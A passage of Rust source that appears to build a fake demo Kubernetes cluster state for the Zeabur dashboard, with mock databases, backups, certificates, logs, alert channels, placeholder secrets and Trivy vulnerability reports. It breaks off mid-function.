                "shop",
                "api-tls",
                "api.shop.example.com",
                &json!([{"type": "Ready", "status": "False", "reason": "DoesNotExist"},
                    {"type": "Issuing", "status": "True", "reason": "DoesNotExist"}]),
            ),
            from(json!({
                "apiVersion": "acme.cert-manager.io/v1", "kind": "Challenge",
                "metadata": {"name": "api-tls-1-3141592", "namespace": "shop"},
                "spec": {"dnsName": "api.shop.example.com", "type": "HTTP-01"},
                "status": {"state": "pending", "presented": true,
                    "reason": "Waiting for HTTP-01 challenge propagation: failed to perform self check GET request 'http://api.shop.example.com/.well-known/acme-challenge/x': dial tcp: lookup api.shop.example.com: no such host"}
            })),
            certificate(
                "billing",
                "api-tls",
                "billing.example.com",
                &json!([{"type": "Ready", "status": "True", "reason": "Ready"}]),
            ),
            certificate(
                "analytics",
                "dashboard-tls",
                "stats.example.com",
                &json!([{"type": "Ready", "status": "False", "reason": "DoesNotExist"},
                    {"type": "Issuing", "status": "False", "reason": "Failed",
                     "message": "The certificate request has failed to complete and will be retried: Failed to wait for order resource \"dashboard-tls-1-2718281\" to become ready: order is in \"errored\" state: Failed to create Order: 429 urn:ietf:params:acme:error:rateLimited: too many certificates already issued for this exact set of identifiers in the last 168h0m0s"}]),
            ),
            usage("vps-1", "1420m", "1730Mi"),
            usage("vps-2", "860m", "3900Mi"),
            from(json!({
                "apiVersion": "apps/v1", "kind": "Deployment",
                "metadata": {"name": "reloader", "namespace": "reloader",
                    "labels": {"app.kubernetes.io/name": "reloader"}},
                "status": {"replicas": 1, "readyReplicas": 1, "availableReplicas": 1}
            })),
            // External Secrets Operator: a SecretStore on OpenBao and the ExternalSecret that
            // keeps shop's `db` Secret in sync with it.
            from(json!({
                "apiVersion": "external-secrets.io/v1", "kind": "SecretStore",
                "metadata": {"name": "openbao", "namespace": "shop",
                    "creationTimestamp": created("openbao")},
                "spec": {"provider": {"vault": {
                    "server": "http://openbao.openbao.svc:8200", "path": "secret", "version": "v2",
                    "auth": {"kubernetes": {"mountPath": "kubernetes", "role": "shop",
                        "serviceAccountRef": {"name": "shop-secrets"}}}}}},
                "status": {"conditions": [{"type": "Ready", "status": "True", "reason": "Valid",
                    "message": "store validated"}]}
            })),
            from(json!({
                "apiVersion": "external-secrets.io/v1", "kind": "ExternalSecret",
                "metadata": {"name": "db", "namespace": "shop",
                    "uid": "6d2f1c58-3a7e-4b0d-9c41-8e5a7b2f0d11",
                    "creationTimestamp": created("db-secret")},
                "spec": {"refreshInterval": "1h",
                    "secretStoreRef": {"name": "openbao", "kind": "SecretStore"},
                    "target": {"name": "db"},
                    "data": [{"secretKey": "password",
                        "remoteRef": {"key": "shop/db", "property": "password"}}]},
                "status": {"refreshTime": minutes_ago(25), "syncedResourceVersion": "1-3a9f",
                    "conditions": [{"type": "Ready", "status": "True", "reason": "SecretSynced",
                        "message": "secret synced", "lastTransitionTime": minutes_ago(25)}]}
            })),
            // Shop's databases: a PostgreSQL the API reads, and an older MongoDB without an app
            // user.
            from(json!({
                "apiVersion": "postgresql.cnpg.io/v1", "kind": "Cluster",
                "metadata": {"name": "orders", "namespace": "shop",
                    "uid": "20000000-0000-0000-0000-000000000001", "resourceVersion": "1",
                    "creationTimestamp": created("orders")},
                "spec": {"instances": 1, "imageName": "ghcr.io/cloudnative-pg/postgresql:17-standard-trixie",
                    "storage": {"size": "5Gi"},
                    "resources": {"requests": {"cpu": "100m", "memory": "512Mi"},
                        "limits": {"cpu": "1", "memory": "512Mi"}}},
                "status": {"phase": "Cluster in healthy state", "readyInstances": 1,
                    "conditions": [{"type": "Ready", "status": "True", "message": "",
                        "reason": "ClusterIsReady", "lastTransitionTime": created("orders")}],
                    "currentPrimary": "orders-1", "writeService": "orders-rw"}
            })),
            // Orders' backups: one done, and one the plugin never wrote back, stuck in `started`.
            from(json!({
                "apiVersion": "postgresql.cnpg.io/v1", "kind": "Backup",
                "metadata": {"name": "orders-20261025-020000", "namespace": "shop",
                    "creationTimestamp": minutes_ago(60 * 31)},
                "spec": {"cluster": {"name": "orders"}, "method": "plugin"},
                "status": {"phase": "completed", "startedAt": minutes_ago(60 * 31),
                    "stoppedAt": minutes_ago(60 * 31 - 4), "backupId": "20261025T020000"}
            })),
            from(json!({
                "apiVersion": "postgresql.cnpg.io/v1", "kind": "Backup",
                "metadata": {"name": "orders-20261026-020000", "namespace": "shop",
                    "creationTimestamp": minutes_ago(60 * 7)},
                "spec": {"cluster": {"name": "orders"}, "method": "plugin"},
                "status": {"phase": "started", "startedAt": minutes_ago(60 * 7)}
            })),
            from(json!({
                "apiVersion": "psmdb.percona.com/v1", "kind": "PerconaServerMongoDB",
                "metadata": {"name": "sessions", "namespace": "shop",
                    "uid": "20000000-0000-0000-0000-000000000002",
                    "creationTimestamp": created("sessions")},
                "spec": {"image": "percona/percona-server-mongodb:8.0.12-4",
                    "replsets": [{"name": "rs0", "size": 3}]},
                "status": {"state": "ready", "mongoVersion": "8.0.12-4",
                    "replsets": {"rs0": {"ready": 3, "size": 3, "status": "ready"}}}
            })),
            from(json!({
                "apiVersion": "postgresql.cnpg.io/v1", "kind": "Cluster",
                "metadata": {"name": "pg", "namespace": "lab",
                    "uid": "00000000-0000-0000-0000-000000000016",
                    "creationTimestamp": created("pg")},
                "spec": {"instances": 1, "imageName": "ghcr.io/cloudnative-pg/postgresql:17-standard-trixie",
                    "storage": {"size": "5Gi"},
                    "plugins": [{"name": "barman-cloud.cloudnative-pg.io", "isWALArchiver": true,
                        "parameters": {"barmanObjectName": "pg-backups"}}]},
                "status": {"phase": "Cluster in healthy state", "readyInstances": 1,
                    "conditions": [
                        {"type": "ContinuousArchiving", "status": "True", "message": "",
                            "reason": "ContinuousArchivingSuccess",
                            "lastTransitionTime": minutes_ago(60 * 24 * 7)},
                        {"type": "Ready", "status": "True", "message": "", "reason": "ClusterIsReady",
                            "lastTransitionTime": minutes_ago(60 * 24 * 7)}],
                    "instanceNames": ["pg-1"],
                    "currentPrimary": "pg-1", "currentPrimaryTimestamp": created("pg"),
                    "writeService": "pg-rw"}
            })),
            from(json!({
                "apiVersion": "psmdb.percona.com/v1", "kind": "PerconaServerMongoDB",
                "metadata": {"name": "mongo", "namespace": "lab",
                    "uid": "00000000-0000-0000-0000-000000000011",
                    "creationTimestamp": created("mongo")},
                "spec": {"image": "percona/percona-server-mongodb:7.0.43-23",
                    "upgradeOptions": {"apply": "7.0-recommended", "schedule": "0 2 * * *"},
                    "replsets": [{"name": "rs0", "size": 1}],
                    "users": [{"name": "app", "db": "app", "roles": [{"name": "readWrite", "db": "app"}]}]},
                "status": {"state": "ready", "mongoVersion": "7.0.43-23",
                    "replsets": {"rs0": {"ready": 1, "size": 1, "status": "ready"}}}
            })),
            // Lab's MySQL, backed up nightly and restored into a copy; a MariaDB and a Dragonfly.
            from(json!({
                "apiVersion": "moco.cybozu.com/v1beta2", "kind": "MySQLCluster",
                "metadata": {"name": "mysql", "namespace": "lab",
                    "uid": "00000000-0000-0000-0000-000000000012",
                    "creationTimestamp": created("mysql"),
                    "annotations": {"zeabur.com/app-database": "app",
                        "zeabur.com/app-secret": "mysql-app"}},
                "spec": {"replicas": 1, "backupPolicyName": "mysql-backups",
                    "podTemplate": {"spec": {"containers": [{"name": "mysqld",
                        "image": "ghcr.io/cybozu-go/moco/mysql:8.4.10",
                        "resources": {"requests": {"cpu": "100m", "memory": "512Mi"}, "limits": {"memory": "1Gi"}}}]}},
                    "volumeClaimTemplates": [{"metadata": {"name": "mysql-data"},
                        "spec": {"accessModes": ["ReadWriteOnce"], "storageClassName": "local-path",
                            "resources": {"requests": {"storage": "10Gi"}}}}]},
                "status": {"conditions": [{"type": "Initialized", "status": "True"},
                    {"type": "Available", "status": "True"}, {"type": "Healthy", "status": "True"}],
                    "currentPrimaryIndex": 0, "syncedReplicas": 1,
                    "backup": {"time": "2026-10-26T03:00:02Z", "elapsed": "41s", "sourceIndex": 0,
                        "sourceUUID": "x", "uuidSet": {}, "binlogFilename": "binlog.000003",
                        "gtidSet": "", "dumpSize": 1, "binlogSize": 1, "workDirUsage": 1, "warnings": []}}
            })),
            from(json!({
                "apiVersion": "v1", "kind": "ServiceAccount",
                "metadata": {"name": "mysql-backup", "namespace": "lab", "resourceVersion": "1"}
            })),
            from(json!({
                "apiVersion": "moco.cybozu.com/v1beta2", "kind": "BackupPolicy",
                "metadata": {"name": "mysql-backups", "namespace": "lab", "resourceVersion": "1",
                    "labels": {"zeabur.com/database": "mysql"}},
                "spec": {"schedule": "0 3 * * *", "concurrencyPolicy": "Forbid",
                    "jobConfig": {"serviceAccountName": "mysql-backup",
                    "bucketConfig": {"bucketName": "lab-backups", "endpointURL": "https://s3.example.com", "usePathStyle": true},
                    "envFrom": [{"secretRef": {"name": "mysql-backups-s3"}}],
                    "threads": 2, "cpu": "500m", "memory": "1Gi",
                    "workVolume": {"ephemeral": {"volumeClaimTemplate": {"spec": {
                        "accessModes": ["ReadWriteOnce"], "storageClassName": "local-path",
                        "resources": {"requests": {"storage": "10Gi"}}}}}}}}
            })),
            from(json!({
                "apiVersion": "batch/v1", "kind": "Job",
                "metadata": {"name": "mysql-app-setup", "namespace": "lab"},
                "status": {"conditions": [{"type": "Complete", "status": "True"}],
                    "completionTime": "2026-09-21T10:03:00Z"}
            })),
            from(json!({
                "apiVersion": "batch/v1", "kind": "Job",
                "metadata": {"name": "moco-backup-mysql-29356020", "namespace": "lab",
                    "ownerReferences": [{"apiVersion": "batch/v1", "kind": "CronJob",
                        "name": "moco-backup-mysql", "uid": "00000000-0000-0000-0000-000000000017",
                        "controller": true}]},
                "spec": {"template": {"spec": {"restartPolicy": "Never", "containers": [{
                    "name": "backup", "image": "ghcr.io/cybozu-go/moco-backup:0.37.0",
                    "args": ["backup", "--threads=2", "--endpoint=https://s3.example.com",
                        "--use-path-style", "lab-backups", "lab", "mysql"]}]}}},
                "status": {"startTime": "2026-10-26T03:00:00Z", "completionTime": "2026-10-26T03:00:44Z"}
            })),
            from(json!({
                "apiVersion": "batch/v1", "kind": "Job",
                "metadata": {"name": "moco-backup-mysql-29350260", "namespace": "lab",
                    "ownerReferences": [{"apiVersion": "batch/v1", "kind": "CronJob",
                        "name": "moco-backup-mysql", "uid": "00000000-0000-0000-0000-000000000017",
                        "controller": true}]},
                "spec": {"template": {"spec": {"restartPolicy": "Never", "containers": [{
                    "name": "backup", "image": "ghcr.io/cybozu-go/moco-backup:0.37.0",
                    "args": ["backup", "--threads=2", "--endpoint=https://s3.example.com",
                        "--use-path-style", "lab-backups", "lab", "mysql"]}]}}},
                "status": {"startTime": "2026-10-22T03:00:00Z", "completionTime": "2026-10-22T03:00:41Z"}
            })),
            from(json!({
                "apiVersion": "moco.cybozu.com/v1beta2", "kind": "MySQLCluster",
                "metadata": {"name": "mysql-restored-1022", "namespace": "lab",
                    "uid": "00000000-0000-0000-0000-000000000013",
                    "creationTimestamp": created("mysql-restored-1022"),
                    "annotations": {"zeabur.com/app-database": "app",
                        "zeabur.com/app-secret": "mysql-app",
                        "zeabur.com/restored-from": "mysql",
                        "zeabur.com/restored-backup": "moco-backup-mysql-29350260",
                        "zeabur.com/restored-time": "2026-10-22T03:00:41Z"}},
                "spec": {"replicas": 1,
                    "podTemplate": {"spec": {"containers": [{"name": "mysqld",
                        "image": "ghcr.io/cybozu-go/moco/mysql:8.4.10",
                        "resources": {"requests": {"cpu": "100m", "memory": "512Mi"}, "limits": {"memory": "1Gi"}}}]}},
                    "volumeClaimTemplates": [{"metadata": {"name": "mysql-data"},
                        "spec": {"accessModes": ["ReadWriteOnce"], "storageClassName": "local-path",
                            "resources": {"requests": {"storage": "10Gi"}}}}]},
                "status": {"restoredTime":"2026-10-22T03:10:00Z", "conditions": [{"type": "Initialized", "status": "True"},
                    {"type": "Available", "status": "True"}, {"type": "Healthy", "status": "True"}],
                    "currentPrimaryIndex": 0, "syncedReplicas": 1}
            })),
            from(json!({
                "apiVersion": "k8s.mariadb.com/v1alpha1", "kind": "MariaDB",
                "metadata": {"name": "mariadb", "namespace": "lab",
                    "uid": "00000000-0000-0000-0000-000000000014",
                    "creationTimestamp": created("mariadb")},
                "spec": {"image": "mariadb:11.8.3", "replicas": 1, "database": "app", "username": "app",
                    "passwordSecretKeyRef": {"name": "mariadb-app", "key": "password"},
                    "rootPasswordSecretKeyRef": {"name": "mariadb-root", "key": "password"},
                    "storage": {"size": "10Gi", "storageClassName": "local-path"},
                    "resources": {"requests": {"cpu": "100m", "memory": "256Mi"}, "limits": {"memory": "512Mi"}}},
                "status": {"conditions": [{"type": "Ready", "status": "True", "reason": "StatefulSetReady"}],
                    "currentPrimary": "mariadb-0"}
            })),
            from(json!({
                "apiVersion": "dragonflydb.io/v1alpha1", "kind": "Dragonfly",
                "metadata": {"name": "dragonfly", "namespace": "lab",
                    "uid": "00000000-0000-0000-0000-000000000015",
                    "creationTimestamp": created("dragonfly")},
                "spec": {"image": "docker.dragonflydb.io/dragonflydb/dragonfly:v1.34.1", "replicas": 1,
                    "authentication": {"passwordFromSecret": {"name": "dragonfly-auth", "key": "password"}},
                    "resources": {"requests": {"cpu": "100m", "memory": "256Mi"}, "limits": {"memory": "512Mi"}},
                    "snapshot": {"cron": "0 * * * *", "persistentVolumeClaimSpec": {
                        "accessModes": ["ReadWriteOnce"], "storageClassName": "local-path",
                        "resources": {"requests": {"storage": "2Gi"}}}}},
                "status": {"phase": "Ready"}
            })),
            from(json!({
                "apiVersion": "seaweed.seaweedfs.com/v1", "kind": "Seaweed",
                "metadata": {"name": "files", "namespace": "lab",
                    "uid": "00000000-0000-0000-0000-000000000001",
                    "creationTimestamp": created("files")},
                "spec": {"image": "chrislusf/seaweedfs:4.48", "volumeServerDiskCount": 1,
                    "master": {"replicas": 1, "persistence": {"enabled": true}},
                    "volume": {"replicas": 1, "requests": {"storage": "10Gi"}},
                    "filer": {"replicas": 1, "persistence": {"enabled": true}},
                    "s3": {"replicas": 1}},
                "status": {"conditions": [{"type": "Ready", "status": "True", "reason": "Ready",
                        "message": "Seaweed cluster is ready"}],
                    "master": {"replicas": 1, "readyReplicas": 1},
                    "volume": {"replicas": 1, "readyReplicas": 1},
                    "filer": {"replicas": 1, "readyReplicas": 1},
                    "s3": {"replicas": 1, "readyReplicas": 1}}
            })),
            from(json!({
                "apiVersion": "seaweed.seaweedfs.com/v1", "kind": "S3Credentials",
                "metadata": {"name": "files-app", "namespace": "lab"},
                "spec": {"seaweedRef": {"name": "files"},
                    "identityRef": {"name": "files-app"}},
                "status": {"phase": "Ready", "accessKey": "ZK4Q8N2M7RXW", "identityName": "files-app",
                    "secretName": "files-app"}
            })),
            from(json!({
                "apiVersion": "seaweed.seaweedfs.com/v1", "kind": "S3Identity",
                "metadata": {"name": "files-app", "namespace": "lab"},
                "spec": {"seaweedRef": {"name": "files"}}
            })),
            from(json!({
                "apiVersion": "seaweed.seaweedfs.com/v1", "kind": "S3Policy",
                "metadata": {"name": "files-app", "namespace": "lab"},
                "spec": {"seaweedRef": {"name": "files"},
                    "statements": [{"effect": "Allow", "actions": ["s3:*"], "resources": ["*"]}]}
            })),
            from(json!({
                "apiVersion": "seaweed.seaweedfs.com/v1", "kind": "S3PolicyBinding",
                "metadata": {"name": "files-app", "namespace": "lab"},
                "spec": {"seaweedRef": {"name": "files"},
                    "policyRef": {"name": "files-app"},
                    "subjects": [{"kind": "S3Identity", "name": "files-app"}]}
            })),
            from(json!({
                "apiVersion": "seaweed.seaweedfs.com/v1", "kind": "Bucket",
                "metadata": {"name": "uploads", "namespace": "lab"},
                "spec": {"clusterRef": {"name": "files"}, "reclaimPolicy": "Delete"},
                "status": {"phase": "Ready", "bucketName": "uploads",
                    "usage": {"sizeBytes": 734_003_200, "objectCount": 1284}}
            })),
            from(json!({
                "apiVersion": "seaweed.seaweedfs.com/v1", "kind": "Bucket",
                "metadata": {"name": "products", "namespace": "lab"},
                "spec": {"clusterRef": {"name": "files"}, "reclaimPolicy": "Retain"},
                "status": {"phase": "Ready", "bucketName": "products",
                    "usage": {"sizeBytes": 96_468_992, "objectCount": 1340}}
            })),
            from(json!({
                "apiVersion": "upgrade.cattle.io/v1", "kind": "Plan",
                "metadata": {"name": "server", "namespace": "system-upgrade"},
                "spec": {"channel": "https://update.k3s.io/v1-release/channels/v1.34",
                         "upgrade": {"image": "rancher/k3s-upgrade"}},
                "status": {"latestVersion": "v1.34.12+k3s1"}
            })),
        ]
        .into_iter()
        .chain(demo_components())
        .chain(live)
        .chain(docs_build())
        .chain(geoip_builds())
        .chain(cdn_key())
        .chain(outside_keys())
        .chain([storefront_build()])
        .chain(has_ai().then(agent_builder))
        .chain([mongodb_community()])
        .chain(checkout_build())
        .chain(people())
        .chain(connected_apps())
        .chain(member_roles())
        .chain(api_tokens())
        .chain(velero())
        .chain(k8up())
        .chain(pg_backups())
        .chain(alerting())
        .chain(cluster_issuers())
        .chain(edited_chart())
        .chain(longhorn_install())
        .chain([helm_chart_config_crd()])
        .map(|mut object| {
            let version = &mut object.metadata.resource_version;
            version.get_or_insert_with(|| "1".to_owned());
            object
        })
        .collect(),
        // The metrics store where Zeabur's recommendation installs it.
        proxied: BTreeMap::from([(
            zeabur_api::settings::default_metrics_store().to_string(),
            answer,
        )]),
        // The log store, at the chart's default address.
        proxied_text: BTreeMap::from([(
            zeabur_api::settings::default_logs_store().to_string(),
            log_store,
        )]),
        forbidden_resources: std::env::var("ZEABUR_DEMO_FORBID")
            .map_or_default(|list| list.split(',').map(str::to_owned).collect()),
        // The same kinds in every namespace too, but pods: a project without its pods says
        // little, and `pods` here is for the cluster page's requests.
        forbidden_in_namespaces: std::env::var("ZEABUR_DEMO_FORBID").map_or_default(|list| {
            list.split(',')
                .filter(|r| *r != "pods")
                .map(str::to_owned)
                .collect()
        }),
        logs: BTreeMap::from([
            ("shop/web-7c9d8-abcde".to_owned(), log.clone()),
            ("shop/web-7c9d8-fghij".to_owned(), log.clone()),
            ("shop/api-5f6b7-k2m4p".to_owned(), log.clone()),
            ("shop/api-5f6b7-q8r1s".to_owned(), log.clone()),
            ("shop/api-5f6b7-x9z3t".to_owned(), log),
            ("shop/worker-84c2d-h7j6k".to_owned(), "\u{1b}[32mINFO\u{1b}[0m consumed 42 jobs".to_owned()),
            ("shop/worker-84c2d-w2e5r".to_owned(), "\u{1b}[31mERROR\u{1b}[0m connect redis:6379: connection refused\npanic: queue unavailable".to_owned()),
            ("shop/redis-0".to_owned(), "Ready to accept connections tcp".to_owned()),
            ("shop/restore-data-redis-0-restore-1-q4knw".to_owned(), "Summary: Restored 4 files/dirs (2.101 MiB) in 0:02\n".to_owned()),
            ("billing/api-5b7d9-c3v8n".to_owned(), billing_log(0)),
            ("billing/api-5b7d9-m1x4q".to_owned(), billing_log(1)),
            (
                "billing/invoice-run-29342880-7xk2p".to_owned(),
                "2026-10-14T02:00:01Z \u{1b}[32mINFO\u{1b}[0m invoice run started for 2026-10-13\n\
                 2026-10-14T02:00:04Z \u{1b}[31mERROR\u{1b}[0m connect db:5432: password authentication failed for user \"billing\"\n\
                 2026-10-14T02:00:04Z exit status 1"
                    .to_owned(),
            ),
            (
                "shop/orders-1".to_owned(),
                "{\"level\":\"info\",\"msg\":\"database system is ready to accept connections\",\"logger\":\"postgres\"}".to_owned(),
            ),
            (
                "shop/sessions-rs0-0".to_owned(),
                "{\"t\":{\"$date\":\"2026-10-14T02:00:00Z\"},\"s\":\"I\",\"c\":\"REPL\",\"msg\":\"Transition to primary complete\"}".to_owned(),
            ),
            (
                "shop/db-0".to_owned(),
                "database system is ready to accept connections".to_owned(),
            ),
        ]),
        name: "k3d-demo".to_owned(),
        // The crash-looping worker's run before the last restart; the other pods have none.
        previous_logs: BTreeMap::from([(
            "shop/worker-84c2d-w2e5r".to_owned(),
            "\u{1b}[31mERROR\u{1b}[0m connect redis:6379: connection refused\npanic: queue unavailable".to_owned(),
        ), (
            // It stops without a word.
            "lab/crasher-6949b848bd-mv6fd".to_owned(),
            String::new(),
        )]),
        secret_values: BTreeMap::from([
            (
                "blog/docs-build-env".to_owned(),
                BTreeMap::from([("NPM_TOKEN".to_owned(), b"demo-token".to_vec())]),
            ),
            (
                "shop/db-credentials".to_owned(),
                BTreeMap::from([
                    ("username".to_owned(), b"shop".to_vec()),
                    (
                        "password".to_owned(),
                        b"correct-horse-battery-staple".to_vec(),
                    ),
                ]),
            ),
            (
                "lab/pg-app".to_owned(),
                BTreeMap::from([
                    ("username".to_owned(), b"app".to_vec()),
                    ("password".to_owned(), b"k7mQ/2vX".to_vec()),
                ]),
            ),
            ("shop/web-certs".to_owned(), demo_certificate()),
            ("shop/worker-certs".to_owned(), demo_certificate()),
            (
                "shop/shared-keys".to_owned(),
                BTreeMap::from([
                    (
                        "SENTRY_DSN".to_owned(),
                        b"https://4f1c@o1.ingest.example.com/7".to_vec(),
                    ),
                    ("MAILER_TOKEN".to_owned(), b"mt_live_51b2".to_vec()),
                ]),
            ),
        ]),
        version: VERSION.to_owned(),
        now: clock().as_second(),
        write_warnings: write_warnings(),
        ..State::default()
    }
}

/// API tokens' ServiceAccounts, and the CA their kubeconfigs carry.
fn api_tokens() -> Vec<DynamicObject> {
    vec![
        api_token("github-actions", "zeabur:alice", 20),
        api_token("grafana", "zeabur:alice", -2),
        api_token("backup-bot", "zeabur:alice", 300),
        from(json!({
            "apiVersion": "v1", "kind": "ConfigMap",
            "metadata": {"name": "kube-root-ca.crt", "namespace": "zeabur-api-tokens", "resourceVersion": "1"},
            "data": {"ca.crt": "-----BEGIN CERTIFICATE-----\nMIIBdzCCAR2gAwIBAgIBADAKBggqhkjOPQQDAjAjMSEwHwYDVQQDDBhrM3Mtc2Vy\ndmVyLWNhQDE3NjE0NjkyMDAwHhcNMjYxMDI2MDkwMDAwWhcNMzYxMDIzMDkwMDAw\n-----END CERTIFICATE-----\n"}
        })),
    ]
}

/// An API token's ServiceAccount, made `days_left` days before it expires (negative: expired).
fn api_token(name: &str, by: &str, days_left: i64) -> DynamicObject {
    use zeabur_plan::api_token;
    let expires = Timestamp::from_second(clock().as_second() + days_left * 86_400)
        .expect("a time")
        .to_string();
    let mut account = api_token::service_account(name, by);
    let metadata = &mut account.metadata;
    metadata.uid = Some(format!("uid-sa-{name}"));
    metadata.resource_version = Some("1".to_owned());
    metadata.creation_timestamp = Some(Time("2026-10-01T09:00:00Z".parse().expect("a time")));
    metadata
        .annotations
        .get_or_insert_default()
        .insert(api_token::EXPIRES_AT_ANNOTATION.to_owned(), expires);
    from_typed(account)
}

/// What one of billing's API replicas wrote: requests, and a slow one now and then.
fn billing_log(replica: u32) -> String {
    (1..=30)
        .map(|i| {
            let ms = (i * 7 + replica * 3) % 40 + 6;
            if i % 11 == 0 {
                format!("2026-10-14T09:{i:02}:12Z \u{1b}[33mWARN\u{1b}[0m POST /invoices 200 {}ms slow query", ms * 30)
            } else {
                format!("2026-10-14T09:{i:02}:12Z \u{1b}[32mINFO\u{1b}[0m GET /invoices/{} 200 {ms}ms", 4100 + i)
            }
        })
        .collect::<Vec<_>>()
        .join("\n")
}

/// The cluster's version: a k3s whose minor is in maintenance and has a newer patch.
const VERSION: &str = "v1.34.10+k3s1";

/// `minutes` before now, as an event time.
/// When a workload was created: a few weeks ago, a different day for each name.
fn alerting_installed() -> bool {
    std::env::var("ZEABUR_DEMO_ALERTING").as_deref() != Ok("none")
}

fn alerting_served() -> Vec<ServedResource> {
    if !alerting_installed() {
        return Vec::new();
    }
    [am::CONFIGS, am::RULES]
        .into_iter()
        .map(|r| ServedResource::readable(r.group, r.version, r.resource, r.kind, true))
        .collect()
}

/// Channels of shop and of the cluster, and the rule set they route.
fn alerting() -> Vec<DynamicObject> {
    use zeabur_modules::alertmanager::{AlertmanagerChannelSettings as S, AlertmanagerEvent as E};
    if !alerting_installed() {
        return Vec::new();
    }
    let channel = |namespace: &str, name: &str, settings: &S, events: &[E], status: Value| {
        let mut object = from_typed(am::config(namespace, name, settings, events));
        object.metadata.resource_version = Some("4".to_owned());
        if let Some(data) = object.data.as_object_mut() {
            data.insert("status".to_owned(), status);
        }
        object
    };
    let operational = json!({"updateStatus": "operational"});
    vec![
        channel(
            "shop",
            "team-alerts",
            &S::Slack {
                webhook_url: "https://hooks.slack.com/services/demo".to_owned(),
            },
            &[E::BuildFailed, E::CrashLoop, E::OutOfMemory],
            operational.clone(),
        ),
        channel(
            "shop",
            "on-call",
            &S::Webhook {
                url: "http://pager.internal/hook".to_owned(),
                bearer_token: String::new(),
            },
            &[E::DatabaseUnhealthy, E::BackupFailed],
            json!({"updateStatus": "failed",
                   "reason": "unable to fetch secret=\"zeabur-notify-on-call\", ns=\"shop\": \
                              secrets \"zeabur-notify-on-call\" not found"}),
        ),
        channel(
            am::CLUSTER_NAMESPACE,
            "admins",
            &S::Telegram {
                bot_token: "demo".to_owned(),
                chat_id: -1_001_234_567,
            },
            &[E::NodeNotReady, E::RuntimeSecurity, E::BackupFailed],
            operational,
        ),
        zeabur_catalog::zeabur::objects("victoria-metrics")
            .expect("Zeabur's alert rules")
            .remove(0),
    ]
}

/// Trivy Operator found known vulnerabilities and a secret in the image of the shop's web, and
/// nothing in the one of its api. A report of the web's previous release is left over.
fn scans(state: &mut State) {
    state.dynamic.push(component_workload(
        "trivy-system",
        "trivy-operator",
        &json!({"app.kubernetes.io/name": "trivy-operator"}),
    ));
    let group = "aquasecurity.github.io";
    let counts = ["Critical", "High", "Medium", "Low", "Unknown"].map(|name| PrinterColumn {
        name: name.to_owned(),
        type_: "integer".to_owned(),
        json_path: format!(".report.summary.{}Count", name.to_lowercase()),
        priority: 1,
    });
    for (resource, kind) in [
        ("vulnerabilityreports", "VulnerabilityReport"),
        ("exposedsecretreports", "ExposedSecretReport"),
    ] {
        state.served.push(ServedResource::readable(
            group, "v1alpha1", resource, kind, true,
        ));
        state
            .printer_columns
            .insert(format!("{resource}.{group}"), counts.to_vec());
    }
    let replica_set = |name: &str, owner: &str, revision: &str| {
        from(json!({"apiVersion": "apps/v1", "kind": "ReplicaSet",
            "metadata": {"name": name, "namespace": "shop", "labels": {"app": owner},
                "annotations": {"deployment.kubernetes.io/revision": revision},
                "ownerReferences": [{"apiVersion": "apps/v1", "kind": "Deployment",
                    "name": owner, "uid": format!("scanned-{owner}"), "controller": true}]}}))
    };
    let report = |kind: &str, of: &str, container: &str, summary: [u32; 5], found: Value| {
        let [critical, high, medium, low, unknown] = summary;
        let list = if kind == "VulnerabilityReport" {
            "vulnerabilities"
        } else {
            "secrets"
        };
        let tag = if container == "web" {
            "1.4.2"
        } else {
            "2.11.0"
        };
        from(
            json!({"apiVersion": format!("{group}/v1alpha1"), "kind": kind,
            "metadata": {"name": format!("replicaset-{of}-{container}"), "namespace": "shop",
                "labels": {"trivy-operator.container.name": container,
                    "trivy-operator.resource.kind": "ReplicaSet",
                    "trivy-operator.resource.name": of, "trivy-operator.resource.namespace": "shop"},
                "ownerReferences": [{"apiVersion": "apps/v1", "kind": "ReplicaSet", "name": of,
                    "uid": of, "controller": true}]},
            "report": {"updateTimestamp": "2026-10-26T03:12:00Z",
                "registry": {"server": "ghcr.io"},
                "artifact": {"repository": format!("example/shop-{container}"), "tag": tag},
                "summary": {"criticalCount": critical, "highCount": high, "mediumCount": medium,
                    "lowCount": low, "unknownCount": unknown},
                list: found}}),
        )
    };
    let flaw = |id: &str, severity: &str, package: &str, now: &str, fixed: &str, title: &str| {
        json!({"vulnerabilityID": id, "severity": severity, "resource": package,
            "installedVersion": now, "fixedVersion": fixed, "title": title,
            "primaryLink": format!("https://avd.aquasec.com/nvd/{}", id.to_lowercase()),
            "publishedDate": "", "lastModifiedDate": ""})
    };
    let found = json!([
        flaw(
            "CVE-2023-44487",
            "HIGH",
            "nghttp2-libs",
            "1.51.0-r1",
            "1.51.0-r2",
            "HTTP/2 rapid reset can use up the server's resources"
        ),
        flaw(
            "CVE-2023-38545",
            "CRITICAL",
            "libcurl",
            "8.3.0-r2",
            "8.4.0-r0",
            "heap based buffer overflow in the SOCKS5 proxy handshake"
        ),
        flaw(
            "CVE-2023-5363",
            "HIGH",
            "libcrypto3",
            "3.1.3-r0",
            "3.1.4-r0",
            "Incorrect cipher key and IV length processing"
        ),
        flaw(
            "CVE-2023-42363",
            "MEDIUM",
            "busybox",
            "1.36.1-r2",
            "",
            "use-after-free in awk"
        ),
    ]);
    let secret = json!([{"target": "/app/.env", "ruleID": "aws-access-key-id",
        "category": "AWS", "severity": "CRITICAL", "title": "AWS Access Key ID",
        "match": "AWS_ACCESS_KEY_ID=********************"}]);
    state.dynamic.extend([
        replica_set("web-scanned-1", "web", "1"),
        replica_set("web-scanned-2", "web", "2"),
        replica_set("api-scanned-1", "api", "1"),
        report(
            "VulnerabilityReport",
            "web-scanned-1",
            "web",
            [9, 9, 9, 9, 0],
            json!([]),
        ),
        report(
            "VulnerabilityReport",
            "web-scanned-2",
            "web",
            [1, 2, 1, 0, 0],
            found,
        ),
        report(
            "ExposedSecretReport",
            "web-scanned-2",
            "web",
            [1, 0, 0, 0, 0],
            secret,
        ),
        report(
            "VulnerabilityReport",
            "api-scanned-1",
            "api",
            [0; 5],
            json!([]),
        ),
    ]);
}

/// Falco saw someone in a terminal of the shop's worker.
fn alerts(state: &mut State) {
    state.dynamic.push(from(json!({
        "apiVersion": "apps/v1", "kind": "DaemonSet",
        "metadata": {"name": "falco", "namespace": "falco",
            "labels": {"app.kubernetes.io/name": "falco"}},
        "status": {"currentNumberScheduled": 1, "desiredNumberScheduled": 1,
            "numberMisscheduled": 0, "numberReady": 1, "numberAvailable": 1}
    })));
    state.served.push(ServedResource::readable(
        "wgpolicyk8s.io",
        "v1alpha2",
        "policyreports",
        "PolicyReport",
        true,
    ));
    let pod = "worker-84c2d-h7j6k";
